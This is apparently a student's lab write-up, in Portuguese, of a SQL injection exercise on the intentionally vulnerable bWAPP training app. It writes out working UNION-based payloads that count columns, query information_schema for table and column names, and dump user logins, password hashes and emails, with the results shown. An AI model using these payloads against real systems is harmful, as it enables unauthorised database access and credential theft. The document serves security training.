# SQL INJECTION

1. Acesse a pagina inicial do OWASP
2. Acesse a aplicação bWAPP
3. Faça login na aplicação utilizando usuário e senha disponibilizados na própria página de login (bee/bug)
4. Na próxima página escolha a opção SQL Injection (Search/GET)
5. Execute as etapas da análise de vulnerabilidade:
6. Reconhecimento (Footprint)
    
    A aplicação parece realizar a busca de títulos de filmes em uma base de dados. Tente buscar alguns títulos comuns como Iron Man por exemplo. Observe o retorno tentando imaginar o mecanismo de busca por de traz da aplicação.
    
7. Varredura (Scanning)
    
    Verifique se a aplicação possui vulnerabilidade a SQL Injection (use ‘ )
    
8. Exploração (Gaining Access)
    
    Injete um código que retorne todos os títulos de filmes cadastrados no BD.
    
9. Escalonamento de privilégios (Maintaining Access)
    1. Descubra a quantidade de colunas da tabela
    2. Descubra o nome da base de dados
    3. Descubra o nome das tabelas do banco de dados
    4. Descubra o nome das colunas da tabela *users* do BD
    5. Faça extração de dados da tabela *users.*


# 1.Acessando a pagina de login do OWASP 

![Login](img/foto1.png)



# 2.Selecionando o SQL Injection (search/get)

![Login](img/foto2.png)


# 3. Reconhecimento (Footprint) aplicando o titulo do nome Iron man 

![Login](img/foto3.png)



# 4. Varredura (Scanning) verificação de vulnerabilidade a Sql injection com use '



![Login](img/foto5.png)

# 5. Exploração (Gaining Access) Retornando os titulos dos filmes cadastrados no BD

![Login](img/foto4.png)


# Tarefa

## 1. Escalonamento de privilégios (Maintaining Access)



## 1.1 Descubra a quantidade de colunas da tabela


![Login](img/foto7.png)

 Descobri que tem 7 colunas utilizando ' ORDER BY 1 -- ... Ate o 8, no 8 deu erro mostrando que não existe mais 


## 1.2 Descubra o nome da base de dados

![Login](img/foto10.png)

 UNION SELECT 1,2,3,4,5,6,7 -- -

e com o resultado coloquei o database() no resultado anterior 

' UNION SELECT 1,2,database(),4,5,6,7 -- -

nome da base: bwapp


## 1.3  Descubra o nome das tabelas do banco de dados


![Login](img/foto11.png)


' UNION SELECT NULL,NULL,GROUP_CONCAT(table_name),NULL,NULL,NULL,NULL
FROM information_schema.tables
WHERE table_schema='bwapp' -- -

utilizei esse comando sql para descobrir o nome das tabelas 

blog,heroes,movies,users. 	

## 1.4 Descubra o nome das colunas da tabela *users* do BD

![Login](img/foto12.png)


' UNION SELECT 1,2,GROUP_CONCAT(column_name),4,5,6,7
FROM information_schema.columns
WHERE table_schema='bwapp'
AND table_name='users' -- -

id,login,password,email,secret,activation_code,activated,reset_code,admin

## 1.5 Faça extração de dados da tabela users.

![Login](img/foto15.png)

' UNION SELECT 1,password,login,email,5,6,7 FROM users -- - 

6885858486f31043e5839c735d99457f045affd0 	A.I.M. 	5 	bwapp-aim@mailinator.com 	Link
6885858486f31043e5839c735d99457f045affd0 	bee 	5 	bwapp-bee@mailinator.com 	Link

